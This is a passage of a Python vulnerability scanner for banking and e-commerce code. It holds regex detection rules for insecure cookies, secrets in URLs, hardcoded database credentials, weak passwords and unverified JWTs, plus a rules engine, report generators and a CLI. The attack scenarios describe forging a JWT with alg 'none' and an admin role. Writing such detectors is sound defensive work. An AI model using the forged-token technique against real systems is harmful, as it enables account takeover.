SHARED_RULES = [
    {
        "id": "SHARED-001",
        "name": "Insecure Session Cookie — Missing Secure/HttpOnly/SameSite",
        "domain": "shared",
        "category": "Session Security",
        "severity": "HIGH",
        "pattern": r'(set_cookie|response\.set_cookie|res\.cookie)\s*\([^)]*\)(?![^;]{0,300}(Secure.*HttpOnly|HttpOnly.*Secure))',
        "flags": re.IGNORECASE,
        "file_types": [".py", ".php", ".js", ".ts", ".java", ".go"],
        "description": "Session cookie without Secure and HttpOnly attributes — susceptible to XSS cookie theft and network interception.",
        "attack_scenario": "XSS on any page steals session cookie, attacker performs account takeover for banking or shopping.",
        "remediation": "Set all three: Secure; HttpOnly; SameSite=Strict on ALL session cookies.",
        "pci_dss": "PCI-DSS v4 Req 8.2.8",
        "owasp": "A07:2021 – Identification and Authentication Failures",
        "mitre_attack": "T1539",
        "cwe": "CWE-614",
        "nist_csf": "PR.AC-07",
        "confidence": "MEDIUM",
    },
    {
        "id": "SHARED-002",
        "name": "Sensitive Data in URL GET Parameter",
        "domain": "shared",
        "category": "Sensitive Data Exposure",
        "severity": "HIGH",
        "pattern": r'(request\.args|req\.query|params\.get)\s*\(\s*["\']?(token|password|secret|api_key|card|ssn|pan|cvv|otp)',
        "flags": re.IGNORECASE,
        "file_types": [".py", ".php", ".js", ".ts", ".java", ".go", ".rb"],
        "description": "Authentication tokens, financial data, or secrets read from URL GET parameters — logged by web servers, proxies, and browsers.",
        "attack_scenario": "Attacker sees ?token=abc123 in shared browser history or proxy log. Replays token to impersonate user.",
        "remediation": "Always use POST body or Authorization header for sensitive data. Never put secrets in URLs.",
        "pci_dss": "PCI-DSS v4 Req 3.3",
        "owasp": "A02:2021 – Cryptographic Failures",
        "mitre_attack": "T1005",
        "cwe": "CWE-598",
        "nist_csf": "PR.DS-01",
        "confidence": "HIGH",
    },
    {
        "id": "SHARED-003",
        "name": "Hardcoded Database Connection String with Credentials",
        "domain": "shared",
        "category": "Hardcoded Credentials",
        "severity": "CRITICAL",
        "pattern": r'(mysql|postgresql|mongodb|mssql|oracle|redis):\/\/[\w]+:[^@\s]{3,}@',
        "flags": re.IGNORECASE,
        "file_types": [".py", ".php", ".js", ".ts", ".java", ".go", ".rb", ".env", ".conf", ".yml", ".yaml", ".json"],
        "description": "Database connection string with embedded credentials in source code. Exposes production database to anyone with source access.",
        "attack_scenario": "Developer commits settings.py with DATABASE_URL=postgresql://admin:ProdPass123@prod-db:5432/banking_db. All customer data exposed.",
        "remediation": "Use environment variables or secrets manager. Rotate credentials immediately if exposed.",
        "pci_dss": "PCI-DSS v4 Req 3.6",
        "owasp": "A02:2021 – Cryptographic Failures",
        "mitre_attack": "T1552.001",
        "cwe": "CWE-798",
        "nist_csf": "PR.DS-01",
        "confidence": "HIGH",
    },
    {
        "id": "SHARED-004",
        "name": "Weak Password Policy — No Complexity Enforcement",
        "domain": "shared",
        "category": "Authentication Weakness",
        "severity": "MEDIUM",
        "pattern": r'(min_length\s*=\s*[1-7]\b|password.*min.*=.*[1-7]\b|minlength\s*=\s*["\'][1-7]["\'])',
        "flags": re.IGNORECASE,
        "file_types": [".py", ".php", ".js", ".ts", ".java", ".go", ".html"],
        "description": "Password minimum length set to 7 or fewer characters. Insufficient for banking or e-commerce applications handling financial data.",
        "attack_scenario": "Short passwords brute-forced offline after credential database compromise. 7-char passwords cracked in minutes with modern GPU rigs.",
        "remediation": "Minimum 12 characters for banking/financial apps. Implement complexity requirements. Check against HaveIBeenPwned database.",
        "pci_dss": "PCI-DSS v4 Req 8.3.6 — Minimum 12-character passwords",
        "owasp": "A07:2021 – Identification and Authentication Failures",
        "mitre_attack": "T1110",
        "cwe": "CWE-521 – Weak Password Requirements",
        "nist_csf": "PR.AC-07",
        "confidence": "MEDIUM",
    },
    {
        "id": "SHARED-005",
        "name": "JWT — Algorithm None / Signature Not Verified",
        "domain": "shared",
        "category": "Authentication Failure",
        "severity": "CRITICAL",
        "pattern": r'(verify\s*=\s*False|algorithms\s*=\s*\[\s*["\']none["\']|options\s*=\s*\{[^}]*verify_signature.*False)',
        "flags": re.IGNORECASE,
        "file_types": [".py", ".php", ".js", ".ts", ".java", ".go", ".rb"],
        "description": "JWT verification disabled or 'none' algorithm accepted. Attacker crafts arbitrary JWT claiming admin/bank-staff role without a valid signature.",
        "attack_scenario": "JWT header: {alg: 'none'}. Payload: {user_id: 1, role: 'admin', balance: 999999}. Accepted by server without verification. Full account takeover.",
        "remediation": "Always verify JWT. Explicitly whitelist RS256/ES256/HS256. Never accept 'none'. Use well-tested JWT library (PyJWT, jsonwebtoken).",
        "pci_dss": "PCI-DSS v4 Req 8 — Authentication management",
        "owasp": "A07:2021 – Identification and Authentication Failures",
        "mitre_attack": "T1078",
        "cwe": "CWE-287",
        "nist_csf": "PR.AC-07",
        "confidence": "HIGH",
    },
]


# =============================================================================
# COMBINED RULES INDEX
# =============================================================================

ALL_DOMAIN_RULES = BANKING_RULES + ECOMMERCE_RULES + SHARED_RULES


# =============================================================================
# RULES ENGINE
# =============================================================================

class DomainRulesEngine:
    SEVERITY_ORDER  = {"CRITICAL": 0, "HIGH": 1, "MEDIUM": 2, "LOW": 3, "INFO": 4}
    SEVERITY_COLORS = {
        "CRITICAL": "\033[91m",
        "HIGH":     "\033[93m",
        "MEDIUM":   "\033[94m",
        "LOW":      "\033[92m",
        "INFO":     "\033[97m",
        "RESET":    "\033[0m",
    }

    def __init__(self, rules: list = None, domain_filter: str = "all", verbose: bool = False):
        """
        domain_filter: "all" | "banking" | "ecommerce"
        """
        raw = rules or ALL_DOMAIN_RULES
        if domain_filter != "all":
            raw = [r for r in raw if r["domain"] in (domain_filter, "shared")]
        self.rules         = raw
        self.domain_filter = domain_filter
        self.verbose       = verbose
        self._compiled: list = []
        self._compile_rules()

    def _compile_rules(self):
        for rule in self.rules:
            try:
                cp = re.compile(rule["pattern"], rule.get("flags", re.IGNORECASE))
                self._compiled.append({**rule, "_compiled": cp})
            except re.error as exc:
                print(f"[WARN] Rule {rule['id']} compile error: {exc}")

    def _should_scan_file(self, path: str, rule: dict) -> bool:
        ext     = Path(path).suffix.lower()
        allowed = rule.get("file_types", [])
        return not allowed or ext in allowed

    def scan_line(self, line: str, line_num: int, file_path: str) -> List[RuleMatch]:
        matches = []
        for rule in self._compiled:
            if not self._should_scan_file(file_path, rule):
                continue
            m = rule["_compiled"].search(line)
            if m:
                matches.append(RuleMatch(
                    rule_id        = rule["id"],
                    rule_name      = rule["name"],
                    domain         = rule["domain"],
                    category       = rule["category"],
                    severity       = rule["severity"],
                    file_path      = file_path,
                    line_number    = line_num,
                    line_content   = line.strip()[:200],
                    matched_pattern= rule["pattern"][:80],
                    description    = rule["description"],
                    attack_scenario= rule["attack_scenario"],
                    remediation    = rule["remediation"],
                    pci_dss        = rule["pci_dss"],
                    owasp          = rule["owasp"],
                    mitre_attack   = rule["mitre_attack"],
                    cwe            = rule["cwe"],
                    nist_csf       = rule["nist_csf"],
                    confidence     = rule["confidence"],
                ))
        return matches

    def scan_file(self, file_path: str) -> List[RuleMatch]:
        findings = []
        try:
            with open(file_path, "r", encoding="utf-8", errors="ignore") as fh:
                for i, line in enumerate(fh, 1):
                    findings.extend(self.scan_line(line, i, file_path))
        except (PermissionError, OSError) as exc:
            if self.verbose:
                print(f"[SKIP] {file_path}: {exc}")
        return findings

    def scan_directory(self, directory: str) -> ScanResult:
        all_findings: List[RuleMatch] = []
        files_scanned = 0
        extensions = {ext for r in self.rules for ext in r.get("file_types", [])}

        for root, dirs, files in os.walk(directory):
            dirs[:] = [
                d for d in dirs
                if not d.startswith(".")
                and d not in {"node_modules", "__pycache__", ".git", "venv", ".venv", "dist", "build"}
            ]
            for fname in files:
                fpath = os.path.join(root, fname)
                if Path(fpath).suffix.lower() in extensions or not extensions:
                    if self.verbose:
                        print(f"  Scanning: {fpath}")
                    all_findings.extend(self.scan_file(fpath))
                    files_scanned += 1

        return self._build_result(directory, "directory", files_scanned, all_findings)

    def scan_target(self, target: str) -> ScanResult:
        p = Path(target)
        if p.is_file():
            return self._build_result(target, "file", 1, self.scan_file(str(p)))
        elif p.is_dir():
            return self.scan_directory(str(p))
        print(f"[ERROR] Target not found: {target}")
        return self._build_result(target, "unknown", 0, [])

    def _build_result(self, target: str, mode: str, files: int,
                      findings: List[RuleMatch]) -> ScanResult:
        seen, unique = set(), []
        for f in findings:
            key = (f.rule_id, f.file_path, f.line_number)
            if key not in seen:
                seen.add(key)
                unique.append(f)

        unique.sort(key=lambda x: (self.SEVERITY_ORDER.get(x.severity, 99),
                                   x.file_path, x.line_number))
        return ScanResult(
            scan_id       = hashlib.md5(f"{target}{datetime.now()}".encode()).hexdigest()[:8],
            target        = str(target),
            scan_mode     = mode,
            domain_filter = self.domain_filter,
            timestamp     = datetime.now(timezone.utc).isoformat(),
            files_scanned = files,
            total_findings= len(unique),
            critical      = sum(1 for f in unique if f.severity == "CRITICAL"),
            high          = sum(1 for f in unique if f.severity == "HIGH"),
            medium        = sum(1 for f in unique if f.severity == "MEDIUM"),
            low           = sum(1 for f in unique if f.severity == "LOW"),
            info          = sum(1 for f in unique if f.severity == "INFO"),
            findings      = unique,
        )


# =============================================================================
# REPORTS
# =============================================================================

def print_console_report(result: ScanResult):
    C   = DomainRulesEngine.SEVERITY_COLORS
    sep = "=" * 80
    print(f"\n{sep}")
    print(f"  DOMAIN SCANNER — Banking & E-Commerce — {result.scan_id}")
    print(sep)
    print(f"  Target  : {result.target}")
    print(f"  Domain  : {result.domain_filter.upper()}")
    print(f"  Time    : {result.timestamp[:19]} UTC | Files: {result.files_scanned}")
    print(f"  Totals  : {result.total_findings} findings")
    print(f"            {C['CRITICAL']}{result.critical} CRITICAL{C['RESET']}  "
          f"{C['HIGH']}{result.high} HIGH{C['RESET']}  "
          f"{C['MEDIUM']}{result.medium} MEDIUM{C['RESET']}")
    print(sep)

    if not result.findings:
        print("  No findings.\n")
        return

    for f in result.findings:
        color = C.get(f.severity, C["RESET"])
        print(f"\n  {color}[{f.severity}]{C['RESET']} {f.rule_id} — {f.rule_name}")
        print(f"  Domain     : {f.domain.upper()}")
        print(f"  File       : {f.file_path}:{f.line_number}")
        print(f"  Code       : {f.line_content[:110]}")
        print(f"  PCI-DSS    : {f.pci_dss}")
        print(f"  OWASP      : {f.owasp}")
        print(f"  MITRE      : {f.mitre_attack}")
        print(f"  CWE        : {f.cwe}")
        print(f"  Scenario   : {textwrap.shorten(f.attack_scenario, 110, placeholder='...')}")
        print(f"  Fix        : {textwrap.shorten(f.remediation, 110, placeholder='...')}")
        print(f"  {'-'*76}")
    print(f"\n{sep}\n")


def generate_json_report(result: ScanResult, output_path: str):
    with open(output_path, "w", encoding="utf-8") as f:
        json.dump(asdict(result), f, indent=2, default=str)
    print(f"[+] JSON report: {output_path}")


def generate_html_report(result: ScanResult, output_path: str):
    sev_color = {
        "CRITICAL": "#dc3545",
        "HIGH":     "#fd7e14",
        "MEDIUM":   "#ffc107",
        "LOW":      "#28a745",
        "INFO":     "#6c757d",
    }
    domain_color = {"banking": "#0d6efd", "ecommerce": "#6610f2", "shared": "#20c997"}

    def badge(text, color):
        return (f'<span style="background:{color};color:white;padding:2px 8px;'
                f'border-radius:4px;font-size:11px;font-weight:700">{html.escape(text)}</span>')

    rows = ""
    for idx, f in enumerate(result.findings, 1):
        rows += (
            f"<tr>"
            f"<td>{idx}</td>"
            f"<td>{badge(f.severity, sev_color.get(f.severity,'#999'))}</td>"
            f"<td>{badge(f.domain.upper(), domain_color.get(f.domain,'#555'))}</td>"
            f"<td><code>{html.escape(f.rule_id)}</code></td>"
            f"<td>{html.escape(f.rule_name)}</td>"
            f"<td>{html.escape(f.category)}</td>"
            f"<td><code>{html.escape(f.file_path[-50:])}</code></td>"
            f"<td>{f.line_number}</td>"
            f"<td><code style='font-size:10px'>{html.escape(f.line_content[:70])}</code></td>"
            f"<td style='font-size:11px'>{html.escape(f.pci_dss[:40])}</td>"
            f"<td style='font-size:11px'>{html.escape(f.owasp)}</td>"
            f"<td style='font-size:11px'>{html.escape(f.cwe[:30])}</td>"
            f"<td style='font-size:11px;color:#0d6efd'>"
            f"{html.escape(f.remediation[:100])}...</td>"
            f"</tr>"
        )

    page = f"""<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1">
  <title>Banking & E-Commerce Vulnerability Report</title>
  <style>
    body{{font-family:'Segoe UI',sans-serif;margin:0;background:#f8f9fa;color:#212529}}
    .hdr{{background:linear-gradient(135deg,#0d1117,#161b22);color:#fff;padding:28px 40px}}
    .hdr h1{{margin:0 0 4px;font-size:24px}}
    .hdr p{{margin:0;opacity:.7;font-size:13px}}
    .summary{{display:flex;gap:14px;padding:20px 40px;flex-wrap:wrap}}
    .stat{{background:#fff;border-radius:8px;padding:14px 20px;text-align:center;
           box-shadow:0 2px 6px rgba(0,0,0,.08);min-width:90px}}
    .stat .n{{font-size:28px;font-weight:800;line-height:1}}
    .stat .l{{font-size:11px;color:#6c757d;margin-top:3px;text-transform:uppercase}}
    .content{{padding:0 40px 40px}}
    .wrap{{overflow-x:auto;border-radius:8px;box-shadow:0 2px 8px rgba(0,0,0,.1)}}
    table{{width:100%;border-collapse:collapse;background:#fff;min-width:1100px}}
    th{{background:#343a40;color:#fff;padding:9px 8px;font-size:11px;text-align:left;white-space:nowrap}}
    td{{padding:7px 8px;font-size:12px;border-bottom:1px solid #dee2e6;vertical-align:top}}
    tr:hover td{{background:#f1f3f5}}
    code{{background:#f8f9fa;padding:1px 4px;border-radius:3px;font-family:monospace;font-size:11px}}
    h2{{padding:16px 40px 8px;color:#343a40;font-size:16px}}
  </style>
</head>
<body>
  <div class="hdr">
    <h1>&#x1F3E6; Banking &amp; E-Commerce Vulnerability Report</h1>
    <p>Scan ID: {html.escape(result.scan_id)} &nbsp;|&nbsp;
       Domain: {html.escape(result.domain_filter.upper())} &nbsp;|&nbsp;
       {html.escape(result.timestamp[:19])} UTC</p>
  </div>
  <div class="summary">
    <div class="stat"><div class="n" style="color:#495057">{result.files_scanned}</div>
      <div class="l">Files</div></div>
    <div class="stat"><div class="n">{result.total_findings}</div>
      <div class="l">Total</div></div>
    <div class="stat"><div class="n" style="color:#dc3545">{result.critical}</div>
      <div class="l">Critical</div></div>
    <div class="stat"><div class="n" style="color:#fd7e14">{result.high}</div>
      <div class="l">High</div></div>
    <div class="stat"><div class="n" style="color:#ffc107">{result.medium}</div>
      <div class="l">Medium</div></div>
  </div>
  <h2>Findings</h2>
  <div class="content">
    <div class="wrap">
      <table>
        <thead><tr>
          <th>#</th><th>Severity</th><th>Domain</th><th>Rule ID</th>
          <th>Rule Name</th><th>Category</th><th>File</th><th>Line</th>
          <th>Code Snippet</th><th>PCI-DSS</th><th>OWASP</th><th>CWE</th>
          <th>Remediation</th>
        </tr></thead>
        <tbody>{rows if rows else '<tr><td colspan="13" style="text-align:center;padding:30px;color:#6c757d">No findings.</td></tr>'}</tbody>
      </table>
    </div>
  </div>
</body></html>"""

    with open(output_path, "w", encoding="utf-8") as f:
        f.write(page)
    print(f"[+] HTML report: {output_path}")


def list_rules(domain_filter: str = "all"):
    C = DomainRulesEngine.SEVERITY_COLORS
    rules = ALL_DOMAIN_RULES
    if domain_filter != "all":
        rules = [r for r in rules if r["domain"] in (domain_filter, "shared")]

    print(f"\n{'ID':<14} {'SEV':<10} {'DOMAIN':<12} {'CATEGORY':<32} RULE NAME")
    print("-" * 110)
    for r in rules:
        c = C.get(r["severity"], C["RESET"])
        print(f"{r['id']:<14} {c}{r['severity']:<10}{C['RESET']} "
              f"{r['domain']:<12} {r['category']:<32} {r['name']}")
    print(f"\nTotal: {len(rules)} rules\n")


# =============================================================================
# CLI
# =============================================================================

def main():
    p = argparse.ArgumentParser(
        description="Banking & E-Commerce Domain Vulnerability Scanner",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=textwrap.dedent("""
        Examples:
          python banking_ecommerce_rules_engine.py --target ./src
          python banking_ecommerce_rules_engine.py --target ./src --domain banking
          python banking_ecommerce_rules_engine.py --target ./src --domain ecommerce --format html
          python banking_ecommerce_rules_engine.py --list-rules --domain banking
        """),
    )
    p.add_argument("--target",  "-t", help="File or directory to scan")
    p.add_argument("--domain",  "-d", choices=["all", "banking", "ecommerce"],
                   default="all", help="Domain filter (default: all)")
    p.add_argument("--format",  "-f", choices=["console", "json", "html", "all"],
                   default="console", help="Output format")
    p.add_argument("--output",  "-o", help="Output file base name")
    p.add_argument("--severity","-s", choices=["CRITICAL","HIGH","MEDIUM","LOW","INFO"],
                   help="Minimum severity")
    p.add_argument("--verbose", "-v", action="store_true")
    p.add_argument("--list-rules", action="store_true", help="List all rules")

    args = p.parse_args()

    if args.list_rules:
        list_rules(args.domain)
        return

    if not args.target:
        p.print_help()
        return

    engine = DomainRulesEngine(domain_filter=args.domain, verbose=args.verbose)
    result = engine.scan_target(args.target)

    if args.severity:
        min_ord = DomainRulesEngine.SEVERITY_ORDER[args.severity]
        result.findings = [
            f for f in result.findings
            if DomainRulesEngine.SEVERITY_ORDER.get(f.severity, 99) <= min_ord
        ]
        result.total_findings = len(result.findings)

    ts   = datetime.now().strftime("%Y%m%d_%H%M%S")
    base = args.output or f"domain_scan_{ts}"
    fmt  = args.format

    if fmt in ("console", "all"):
        print_console_report(result)
    if fmt in ("json", "all"):
        out = base if fmt == "json" else f"{base}.json"
        if not out.endswith(".json"): out += ".json"
        generate_json_report(result, out)
    if fmt in ("html", "all"):
        out = base if fmt == "html" else f"{base}.html"
        if not out.endswith(".html"): out += ".html"
        generate_html_report(result, out)

    sys.exit(2 if result.critical else 1 if result.high else 0)


if __name__ == "__main__":
    main()
